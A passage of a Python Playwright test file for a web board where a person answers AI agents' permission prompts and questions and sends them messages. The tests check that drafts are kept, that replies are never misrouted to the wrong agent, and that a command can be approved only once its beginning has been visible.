    page.locator("#board-pane #reply-history article", has_text="Report number 2").get_by_role("button", name="Reply").click()
    page.keyboard.type("Please stop before")
    field.focus()
    page.keyboard.press("End")
    if change == "done":
        with conn:
            tasks.update(conn, job, time.time(), state="done")
    elif change == "added":
        with conn:
            tasks.add(conn, "Another job", time.time(), owner="web-sid")
    else:
        _job(conn, tid, "Something else")
    _refresh(page)
    page.wait_for_timeout(700)
    page.keyboard.type(" you delete the table")
    expect(field).to_have_value("Please stop before you delete the table")
    page.keyboard.press("Enter")
    expect(field).to_have_value("")
    body, refs = conn.execute("SELECT body, refs FROM message WHERE sender='user'").fetchone()
    assert body == "Please stop before you delete the table"
    assert "#" + report in json.loads(refs)


@pytest.mark.parametrize("event", ["comes", "goes", "comes unseen"])
def test_a_question_that_comes_or_goes_does_not_lock_the_message(dispatcher_page, seeded, event):
    page, expect = dispatcher_page
    conn, tid = seeded
    root = _job(conn, tid)
    now = time.time()
    with conn:
        _turn(conn, "web-sid", now - 200, now - 80)

    def comes():
        with conn:
            reply = mailbox.send(conn, kind="reply", sender="web-sid", to_type="session", to_value="desk", reply_to=root, body="Shall I delete the old table?",
                                 sender_verified=True, now=time.time())
        waittab.mark(conn, "web-sid", lanes.REPLY_REASON, time.time(), move=False, reply_id=reply)
    if event == "goes":
        comes()
    _open(page)
    page.locator('#board [data-card="session:web-sid"] .open').click()
    field = page.locator("#reply-body")
    field.click()
    page.keyboard.type("Please stop before")
    if event == "comes unseen":  # the page does not know it yet when the message is sent
        page.route("**/api/board*", lambda route: route.abort())
    if event == "goes":
        waittab.clear(conn, "web-sid", time.time())
        conn.commit()
    else:
        comes()
    if event != "comes unseen":
        _refresh(page)
        page.wait_for_timeout(700)
    page.keyboard.type(" you delete the table")
    expect(field).to_have_value("Please stop before you delete the table")
    page.keyboard.press("Enter")
    expect(field).to_have_value("")
    subject, body = conn.execute("SELECT subject, body FROM message WHERE sender='user'").fetchone()
    assert body == "Please stop before you delete the table"
    assert (subject == "Not the answer to what you are asking") == (event != "goes")  # and the agent is told so
    assert conn.execute("SELECT count(*) FROM session_wait WHERE cleared_at IS NULL").fetchone()[0] == (event != "goes")


def test_a_question_of_the_dispatcher_marks_none_of_its_tasks(browser_api, seeded):
    conn, _ = seeded
    now = time.time()
    _ask(conn, "a", "q-1", 100, "question", "All merged. Shall I deploy?")
    assert tasks.question_since(conn, "a", now)
    with conn:  # it holds many, and which one it means is not known
        conn.execute("INSERT OR REPLACE INTO session_role(session_id, role, assigned_at) VALUES('a', 'dispatcher', ?)", (now,))
    assert tasks.question_since(conn, "a", now) is None


def _reassign(conn, job, sid):
    with conn:
        conn.execute("UPDATE task SET owner=? WHERE id=?", (sid, job))
        conn.execute("UPDATE assignment SET session_id=? WHERE task_id=?", (sid, job))


@pytest.mark.parametrize("stays", [True, False])
def test_words_for_one_agent_never_show_in_the_chat_of_another(dispatcher_page, seeded, delivered, stays):
    """The task went from A to B, and with it the words that were meant for A."""
    page, expect = dispatcher_page
    conn, tid = seeded
    root = _job(conn, tid)
    now = time.time()
    with conn:
        _turn(conn, "web-sid", now - 200, now - 80)
        if stays:
            _pr(conn, "web-sid", 7, now)
    _ask(conn, "b", "b-1", 60)
    job, = conn.execute("SELECT id FROM task WHERE handoff_id=?", (root,)).fetchone()
    _open(page)
    field = page.locator("#reply-body")
    page.locator('#board [data-card="session:web-sid"] .open').click()
    field.fill("Wait.")
    _reassign(conn, job, "b")
    if not stays:
        with conn:
            conn.execute("UPDATE agent_session SET ended_at=? WHERE session_id='web-sid'", (time.time(),))
    _refresh(page)
    page.wait_for_timeout(QUIET)
    _card(page, "session:b").locator(".open").click()
    expect(page.locator('#board [data-card="session:b"].on')).to_be_visible()
    expect(page.locator("#conversation")).to_be_visible()
    expect(field).to_have_value("")
    field.fill("Drop the old table.")
    field.press("Enter")
    expect(field).to_have_value("")
    assert conn.execute("SELECT to_value, body FROM message WHERE sender='user'").fetchall() == [("b", "Drop the old table.")]
    page.locator("#board-pane .x").click()  # the columns beside an open chat are folded
    page.wait_for_timeout(QUIET)
    if stays:
        page.locator('#board [data-card="session:web-sid"] .open').click()
        expect(field).to_have_value("Wait.")
    else:  # nothing opens its chat any more
        expect(page.locator("#board-log")).to_contain_text('so your message was not sent. "Wait."')


@pytest.mark.parametrize("answer", ["Allow", "Deny"])
def test_a_message_after_an_answer_is_an_ordinary_message(dispatcher_page, seeded, delivered, answer):
    """The wait stays open until the command ends. Nothing is being asked any more."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 60)
    waittab.mark(conn, "a", "permission", time.time() - 60, move=False)
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), answer).click()
    expect(_card(page, "session:a")).to_contain_text(f"You answered: {answer}")
    with conn:  # the hook has done its work; the tool has not ended
        conn.execute("UPDATE remote_ask SET state='done', answer=?, answered_at=? WHERE token='a-1'", (answer[0].lower().replace("a", "y").replace("d", "n"), time.time()))
    _refresh(page)
    page.wait_for_timeout(QUIET)
    page.locator('#board [data-card="session:a"] .open').click()
    page.locator("#reply-body").fill("Please go on in another way.")
    page.locator("#reply-body").press("Enter")
    expect(page.locator("#reply-body")).to_have_value("")
    assert conn.execute("SELECT count(*) FROM session_wait WHERE session_id='a' AND cleared_at IS NULL").fetchone()[0] == 1
    assert conn.execute("SELECT subject, body FROM message WHERE sender='user'").fetchall() == [(None, "Please go on in another way.")]


@pytest.mark.parametrize("closed", [True, False])
def test_words_for_an_agent_that_left_the_board_are_in_the_log(dispatcher_page, seeded, delivered, closed):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 60)
    _open(page)
    _card(page, "session:a").locator(".open").click()
    page.locator("#reply-body").fill("Keep the old table.")
    if closed:
        page.locator("#board-pane .x").click()
    with conn:  # /compact and the like: the same agent goes on under another ID
        conn.execute("INSERT INTO agent_session(session_id, agent, started_at, last_seen_at) VALUES('a2', 'claude', ?, ?)", (time.time(), time.time()))
        conn.execute("UPDATE agent_session SET ended_at=?, continued_in='a2' WHERE session_id='a'", (time.time(),))
    for _ in range(2):
        _refresh(page)
    log = page.locator("#board-log")
    if not closed:  # as long as the chat is open the words stay in their box, and only there
        expect(page.locator("#reply-body")).to_have_value("Keep the old table.")
        expect(log).not_to_contain_text("Keep the old table.")
        page.locator("#board-pane .x").click()
    expect(log).to_contain_text('Work of a: the agent left the board, so your message was not sent. "Keep the old table."')
    assert log.inner_text().count("Keep the old table.") <= 1


def test_a_message_that_was_refused_is_never_written_over(dispatcher_page, seeded):
    """On the session page the box moves on with the work of the agent. What the server refused came back unseen, and the next keys replaced it."""
    page, expect = dispatcher_page
    conn, tid = seeded
    root = _job(conn, tid)
    job, = conn.execute("SELECT id FROM task WHERE handoff_id=?", (root,)).fetchone()
    page.evaluate("openView('sessions', 'web-sid')")
    field = page.locator("#reply-body")
    held = []
    page.route("**/api/messages", lambda route: held.append(route))
    field.fill("First message")
    field.press("Enter")
    page.wait_for_timeout(200)
    with conn:
        tasks.update(conn, job, time.time(), state="done")
    _refresh(page)
    held[0].continue_()
    page.unroute("**/api/messages")
    page.wait_for_timeout(500)
    field.fill("Second message")
    field.press("Enter")
    expect(field).to_have_value("First message")  # refused, and on the screen again
    assert [body for body, in conn.execute("SELECT body FROM message WHERE sender='user'")] == ["Second message"]


def test_unsent_words_in_the_log_survive_a_reload(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 60)
    _open(page)
    _card(page, "session:a").locator(".open").click()
    page.locator("#reply-body").fill("Keep the old table. 한글 🙂")
    page.locator("#board-pane .x").click()
    with conn:
        conn.execute("UPDATE agent_session SET ended_at=? WHERE session_id='a'", (time.time(),))
        conn.execute("UPDATE task SET state='done', done_at=? WHERE owner='a'", (time.time(),))
    _refresh(page)
    log = page.locator("#board-log")
    expect(log).to_contain_text("Keep the old table. 한글 🙂")
    page.reload()
    page.locator("#board .column").first.wait_for()
    expect(log).to_contain_text("Keep the old table. 한글 🙂")
    expect(log).to_have_class("lost")  # marked until it is read


@pytest.mark.parametrize("late", ["slow", "failed"])
def test_a_chat_that_opens_late_takes_no_keys_from_another_field(dispatcher_page, seeded, delivered, late):
    """"Send in the chat" of A, then an answer for B: the rest of B's answer went to A."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, kind="question", summary="Which name?")
    _ask(conn, "b", "b-1", 60, kind="question", summary="Which database?")
    _open(page)
    _card(page, "session:a").locator("textarea").fill("first words")
    _close(conn, "a-1")
    with conn:
        _turn(conn, "a", time.time() - 900, time.time() - 800)
    _refresh(page)
    held = []
    page.route("**/api/linked/sessions/a", lambda route: held.append(route))
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a").locator(".left"), "Send in the chat").click()
    field = _card(page, "session:b").locator("textarea")
    page.wait_for_timeout(QUIET)
    field.click()
    page.keyboard.type("Not the ")
    held[0].continue_() if late == "slow" else held[0].fulfill(status=503, body="{}")
    page.unroute("**/api/linked/sessions/a")
    _refresh(page)
    expect(page.locator("#conversation")).to_be_visible()
    page.keyboard.type("production one")
    expect(field).to_have_value("Not the production one")
    expect(page.locator("#reply-body")).to_have_value("")
    left = page.locator("#board-pane .left")  # where it was, with its button
    expect(left.locator("textarea")).to_have_value("first words")
    page.wait_for_timeout(QUIET)
    _button(left, "Send in the chat").click()
    expect(page.locator("#reply-body")).to_have_value(re.compile("first words"))


@pytest.mark.parametrize("change", ["none", "job", "question"])
def test_a_message_sent_again_counts_once(dispatcher_page, seeded, change):
    """The server has it, but its answer was lost. The page says so and asks to send it again."""
    page, expect = dispatcher_page
    conn, tid = seeded
    root = _job(conn, tid)
    now = time.time()
    with conn:
        _turn(conn, "web-sid", now - 200, now - 80)
        _pr(conn, "web-sid", 7, now)
    _open(page)
    page.locator('#board [data-card="session:web-sid"] .open').click()
    page.route("**/api/messages", lambda route: (route.fetch(), route.abort()))
    field = page.locator("#reply-body")
    field.fill("Add one more row to the table")
    field.press("Enter")
    expect(page.locator("#reply-status")).to_contain_text("Save not confirmed")
    with conn:
        if change == "job":
            tasks.update(conn, conn.execute("SELECT id FROM task WHERE handoff_id=?", (root,)).fetchone()[0], time.time(), state="done")
    if change == "question":
        with conn:
            reply = mailbox.send(conn, kind="reply", sender="web-sid", to_type="session", to_value="desk", reply_to=root, body="Shall I go on?", sender_verified=True, now=time.time())
        waittab.mark(conn, "web-sid", lanes.REPLY_REASON, time.time(), move=False, reply_id=reply)
    _refresh(page)
    page.unroute("**/api/messages")
    expect(field).to_have_value("Add one more row to the table")
    field.press("Enter")
    expect(field).to_have_value("")
    assert conn.execute("SELECT body FROM message WHERE sender='user'").fetchall() == [("Add one more row to the table",)]


def test_the_log_does_not_call_a_message_unsent_that_may_have_arrived(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 60)
    _open(page)
    _card(page, "session:a").locator(".open").click()
    page.route("**/api/messages", lambda route: (route.fetch(), route.abort()))
    page.locator("#reply-body").fill("Please push it")
    page.locator("#reply-body").press("Enter")
    expect(page.locator("#reply-status")).to_contain_text("Save not confirmed")
    page.locator("#board-pane .x").click()
    with conn:
        conn.execute("UPDATE agent_session SET ended_at=? WHERE session_id='a'", (time.time(),))
        conn.execute("UPDATE task SET state='done', done_at=? WHERE owner='a'", (time.time(),))
    _refresh(page)
    log = page.locator("#board-log")
    expect(log).to_contain_text('it is unknown whether your last message arrived. "Please push it"')
    expect(log).not_to_contain_text("was not sent")


def test_a_reply_to_a_message_of_ended_work_can_still_be_sent(dispatcher_page, seeded):
    """On the session page. The server refuses the old thread; the words stay, and one press sends them without it."""
    page, expect = dispatcher_page
    conn, tid = seeded
    root = _job(conn, tid)
    with conn:
        mailbox.send(conn, kind="reply", sender="web-sid", to_type="session", to_value="desk", reply_to=root, body="Report number 2", sender_verified=True, now=time.time() - 30)
    job, = conn.execute("SELECT id FROM task WHERE handoff_id=?", (root,)).fetchone()
    page.evaluate("openView('sessions', 'web-sid')")
    field = page.locator("#reply-body")
    page.locator("#reply-history article", has_text="Report number 2").get_by_role("button", name="Reply").click()
    page.keyboard.type("Please stop before")
    with conn:
        tasks.update(conn, job, time.time(), state="done")
    _job(conn, tid, "Something else")
    _refresh(page)
    page.wait_for_timeout(700)
    page.keyboard.type(" you delete the table")
    field.press("Enter")
    page.locator("#reply-move").click()
    expect(field).to_have_value("Please stop before you delete the table")
    field.press("Enter")
    expect(field).to_have_value("")
    assert [body for body, in conn.execute("SELECT body FROM message WHERE sender='user'")] == ["Please stop before you delete the table"]


def _swap(page, pattern, change):
    """The server, or anything on the way, gives this page a wrong address."""
    def handle(route):
        response = route.fetch()
        if response.status != 200:  # nothing new
            return route.fulfill(response=response)
        data = response.json()
        change(data)
        route.fulfill(response=response, json=data)
    page.route(pattern, handle)


@pytest.mark.parametrize("kind", ["permission", "choice", "question"])
def test_an_answer_never_goes_to_another_agent_than_the_card_shows(dispatcher_page, seeded, delivered, kind):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, kind, "Which one?", ["Red", "Blue"] if kind == "choice" else None)
    _ask(conn, "b", "b-1", 60, kind, "Which other?", ["Red", "Blue"] if kind == "choice" else None)

    def change(data):  # the card of A carries the question of B, and the other way round
        a, b = ([card for card in data["cards"] if card["id"] == name][0] for name in ("session:a", "session:b"))
        a["requests"], b["requests"] = b["requests"], a["requests"]
    board = re.compile(r"/api/board")
    _swap(page, board, change)
    _open(page)
    card = _card(page, "session:a")
    page.wait_for_timeout(QUIET)
    if kind == "question":
        card.locator("textarea").fill("Oak")
        card.locator("textarea").press("Enter")
    else:
        _button(card, "Red" if kind == "choice" else "Allow").click()
    expect(card).to_contain_text("Not sent: it would have gone to another agent than the one on the screen.")
    assert delivered == []
    if kind == "question":
        expect(card.locator("textarea")).to_have_value("Oak")
    page.unroute_all(behavior="ignoreErrors")  # one answer may be on its way through _swap
    conn.execute("UPDATE task SET title='Work of b again' WHERE owner='b'")
    conn.commit()
    _refresh(page)
    good = _card(page, "session:b")  # and with the right address it answers
    expect(good).to_contain_text("Work of b again")
    page.wait_for_timeout(QUIET)
    if kind == "question":
        good.locator("textarea").fill("Elm")
        good.locator("textarea").press("Enter")
    else:
        _button(good, "Red" if kind == "choice" else "Allow").click()
    expect(good).to_contain_text("You answered")
    assert [token for token, _ in delivered] == ["b-1"]


@pytest.mark.parametrize("wrong", ["address", "name"])
def test_a_message_never_goes_to_another_agent_than_the_chat_shows(dispatcher_page, seeded, delivered, wrong):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _ask(conn, "b", "b-1", 60)
    if wrong == "address":  # the chat of A is answered with the row of B
        page.route("**/api/linked/sessions/a", lambda route: route.fulfill(response=route.fetch(url=route.request.url.replace("/sessions/a", "/sessions/b"))))
    _open(page)
    page.wait_for_timeout(QUIET)
    _card(page, "session:a").locator(".open").click()
    field = page.locator("#reply-body")
    field.fill("Drop the old table.")
    if wrong == "name":  # the name above the chat has changed, and the box has not
        page.route(re.compile(r"/api/board"), lambda route: route.abort())
        page.evaluate("() => { document.getElementById('board-pane').dataset.to = 'b'; }")
    field.press("Enter")
    expect(page.locator("#reply-status")).to_contain_text("Not sent: it would have gone to another agent than the one on the screen.")
    expect(field).to_have_value("Drop the old table.")
    assert conn.execute("SELECT count(*) FROM message WHERE sender='user'").fetchone()[0] == 0


def test_a_button_on_the_card_of_another_agent_sends_nothing(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _open(page)
    page.route(re.compile(r"/api/board"), lambda route: route.abort())
    page.evaluate("""() => { document.querySelector('#board [data-card="session:a"]').dataset.card = 'session:b'; }""")
    page.wait_for_timeout(QUIET)
    _button(page.locator('#board [data-card="session:b"]'), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("Not sent: it would have gone to another agent than the one on the screen.")
    assert delivered == []


def _long(name, lines=40):
    return "\n".join([f"cd /w/{name}", *(f"uv run python tools/{name}_{i}.py" for i in range(lines))])


@pytest.mark.parametrize("size", [(1440, 789), (720, 450), (1440, 900), (390, 844)])
@pytest.mark.parametrize("first", ["stays", "closes"])
def test_a_command_is_allowed_only_after_its_beginning_was_on_the_screen(dispatcher_page, seeded, delivered, size, first):
    """The "Allow" of a second request came to where the first one was, with only the end of its command in view."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 60, summary=_long("first"))
    _open(page)
    page.set_viewport_size({"width": size[0], "height": size[1]})
    page.wait_for_timeout(QUIET)
    _card(page, "session:a").locator(".opens").click()
    allow = page.locator("#board-pane .answer").get_by_role("button", name="Allow", exact=True)
    expect(allow).to_have_count(1)
    page.wait_for_timeout(QUIET)
    allow.scroll_into_view_if_needed()  # the user has read to the end
    page.wait_for_timeout(QUIET)
    spot = allow.bounding_box()
    _ask(conn, "a", "a-2", 1, summary=_long("second"))
    if first == "closes":
        _close(conn, "a-1")
    _refresh(page)
    code = page.locator("#board-pane code", has_text="cd /w/second")
    expect(code).to_be_visible()
    page.wait_for_timeout(QUIET)
    page.mouse.click(spot["x"] + spot["width"] / 2, spot["y"] + spot["height"] / 2)
    page.wait_for_timeout(300)
    assert "a-2" not in [token for token, _ in delivered]
    if first == "stays":
        assert [token for token, _ in delivered] == ["a-1"]  # the hand was on it, and it stayed there
        return
    # Whatever is pressed next: the second command is not allowed before its first line was in view.
    box = page.locator("#board-pane .request", has=page.locator("code", has_text="cd /w/second"))
    button = box.get_by_role("button", name="Allow", exact=True)
    button.focus()  # with the keyboard, which goes to the end of the command
    page.keyboard.press("Enter")
    page.wait_for_timeout(60)
    page.keyboard.press("Enter")  # pressed twice, as a hurried hand does
    page.wait_for_timeout(300)
    assert "a-2" not in [token for token, _ in delivered]
    expect(box).to_contain_text("Not sent yet. Read it from its beginning, then press again.")
    page.keyboard.press("Enter")  # and once more: the button has the focus, and is below the window now
    page.wait_for_timeout(300)
    assert "a-2" not in [token for token, _ in delivered]
    top = code.evaluate("el => el.getBoundingClientRect().top")
    assert 0 <= top < size[1] - 16, "the page goes to the beginning"
    page.wait_for_timeout(QUIET)
    button.scroll_into_view_if_needed()
    page.wait_for_timeout(QUIET)
    button.click()
    expect(page.locator("#board-pane")).to_contain_text("You answered: Allow")
    assert delivered[-1] == ("a-2", "y")


@pytest.mark.parametrize("gap", [60, 180])
def test_a_second_enter_allows_nothing_that_nobody_can_have_read(dispatcher_page, seeded, delivered, gap):
    """The command fits the window: the refused press brings all of it into view, and the next press of the same hand follows at once."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 60, summary=_long("first"))
    _open(page, 1440, 700)
    page.wait_for_timeout(QUIET)
    _card(page, "session:a").locator(".opens").click()
    page.wait_for_timeout(QUIET)
    _ask(conn, "a", "a-2", 1, summary=_long("second", 14))
    _refresh(page)
    box = page.locator("#board-pane .request", has=page.locator("code", has_text="cd /w/second"))
    allow, code = box.get_by_role("button", name="Allow", exact=True), box.locator("code")
    # Its button is near the top of the pane and has the focus. Its first line is above, and was not in view.
    allow.evaluate("""el => { const pane = document.getElementById('board-pane');
      pane.scrollTop += el.getBoundingClientRect().top - pane.getBoundingClientRect().top - 60; el.focus({preventScroll: true}); }""")
    page.wait_for_timeout(QUIET)
    assert code.evaluate("el => el.getBoundingClientRect().top < document.getElementById('board-pane').getBoundingClientRect().top")
    page.keyboard.press("Enter")
    page.wait_for_timeout(gap)
    expect(box).to_contain_text("Not sent yet. Read it from its beginning, then press again.")
    page.keyboard.press("Enter")
    page.wait_for_timeout(200)
    assert delivered == []
    page.wait_for_timeout(QUIET)
    allow.focus()
    page.keyboard.press("Enter")  # now it has been there to read
    expect(page.locator("#board-pane")).to_contain_text("You answered: Allow")
    assert delivered == [("a-2", "y")]


@pytest.mark.parametrize("size", [(1440, 900), (390, 664)])
@pytest.mark.parametrize("press", ["last", "text"])
def test_a_question_with_many_options_can_be_answered(dispatcher_page, seeded, delivered, size, press):
    """The first option may be far above the one that is pressed, and above the field."""
    page, expect = dispatcher_page
    conn, _ = seeded
    options = [f"Way {i}: keep both tables, and copy the new rows every night until the end of month {i}" for i in range(1, 9)]
    _ask(conn, "a", "a-1", 60, kind="choice" if press == "last" else "question", summary="Which way?\n" + "\n".join(f"Reason {i}" for i in range(20)), options=options)
    _open(page, *size)
    page.wait_for_timeout(QUIET)
    _card(page, "session:a").locator(".opens, .open").first.click()
    box = page.locator("#board-pane .request")
    page.wait_for_timeout(QUIET)
    if press == "last":
        button = box.get_by_role("button", name=re.compile("Way 8"))
    else:
        box.locator("textarea").fill("Another way")
        button = box.get_by_role("button", name="Send answer")
    button.scroll_into_view_if_needed()
    page.wait_for_timeout(QUIET)
    button.click()
    expect(page.locator("#board-pane .said")).to_contain_text("You answered")
    assert len(delivered) == 1


@pytest.mark.parametrize("change", ["quote", "note", "later"])
def test_another_message_after_a_lost_receipt_is_another_message(dispatcher_page, seeded, change):
    """Only the same message goes out again as the same one: not with another quote or mode, and not the same words written later."""
    page, expect = dispatcher_page
    conn, tid = seeded
    root = _job(conn, tid)
    now = time.time()
    with conn:
        plans = [mailbox.send(conn, kind="reply", sender="web-sid", to_type="session", to_value="desk", reply_to=root, body=f"Plan {name}", sender_verified=True, now=now - 90 + i)
                 for i, name in enumerate("AB")]
        _turn(conn, "web-sid", now - 200, now - 80)
        _pr(conn, "web-sid", 7, now)
    _open(page)
    page.locator('#board [data-card="session:web-sid"] .open').click()
    field = page.locator("#reply-body")
    quote = lambda name: page.locator("#board-pane #reply-history article", has_text=f"Plan {name}").get_by_role("button", name="Reply").click()
    if change == "quote":
        quote("A")
    page.route("**/api/messages", lambda route: (route.fetch(), route.abort()) if change == "later" else route.abort())
    field.fill("Yes, do this one")
    field.press("Enter")
    expect(page.locator("#reply-status")).to_contain_text("Save not confirmed")
    page.unroute("**/api/messages")
    if change == "quote":
        quote("B")
    elif change == "note":
        page.locator("#reply-mode").select_option("note")
    else:
        field.fill("")
        field.fill("Yes, do this one")
    field.focus()
    field.press("Enter")
    expect(field).to_have_value("")
    rows = conn.execute("SELECT body, refs, priority FROM message WHERE sender='user' ORDER BY created_at").fetchall()
    assert {body for body, _, _ in rows} == {"Yes, do this one"}
    if change == "quote":
        assert [json.loads(refs) for _, refs, _ in rows] == [["#" + plans[1]]]
    elif change == "note":
        assert len(rows) == 1 and rows[0][2] != "wake"
    else:
        assert len(rows) == 2


def test_the_box_takes_the_rest_when_the_agent_ends(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 60)
    _open(page)
    _card(page, "session:a").locator(".open").click()
    field = page.locator("#reply-body")
    field.click()
    page.keyboard.type("Please stop before")
    with conn:
        conn.execute("UPDATE agent_session SET ended_at=? WHERE session_id='a'", (time.time(),))
        conn.execute("UPDATE task SET state='done', done_at=? WHERE owner='a'", (time.time(),))
    _refresh(page)
    page.wait_for_timeout(700)
    page.keyboard.type(" you delete the table")
    expect(field).to_have_value("Please stop before you delete the table")
    expect(page.locator("#reply-send")).to_be_disabled()
    page.locator("#board-pane .x").click()
    expect(page.locator("#board-log")).to_contain_text('was not sent. "Please stop before you delete the table"')


def test_the_board_goes_on_after_a_refused_press(dispatcher_page, seeded, delivered):
    """The question closed elsewhere after the press was refused, and the board stood still from then on."""
    page, expect = dispatcher_page
    conn, _ = seeded
    errors = []
    page.on("pageerror", lambda error: errors.append(str(error)))
    _ask(conn, "a", "a-1", 60, summary=_long("first"))
    _open(page)
    page.wait_for_timeout(QUIET)
    _card(page, "session:a").locator(".opens").click()
    allow = page.locator("#board-pane .answer").get_by_role("button", name="Allow", exact=True)
    page.route(re.compile(r"/api/board"), lambda route: route.abort())
    page.wait_for_timeout(QUIET)
    page.evaluate("() => { document.getElementById('board-pane').dataset.chat = 'session:x'; }")  # any reason to refuse
    allow.focus()
    page.keyboard.press("Enter")
    expect(page.locator("#board-pane .refused")).to_contain_text("Not sent")
    page.unroute(re.compile(r"/api/board"))
    _close(conn, "a-1")
    _ask(conn, "b", "b-1", 5)
    _refresh(page)
    expect(_card(page, "session:b")).to_be_visible()
    expect(page.locator("#board-log")).to_contain_text("Not delivered: Allow.")
    assert errors == [] and delivered == []
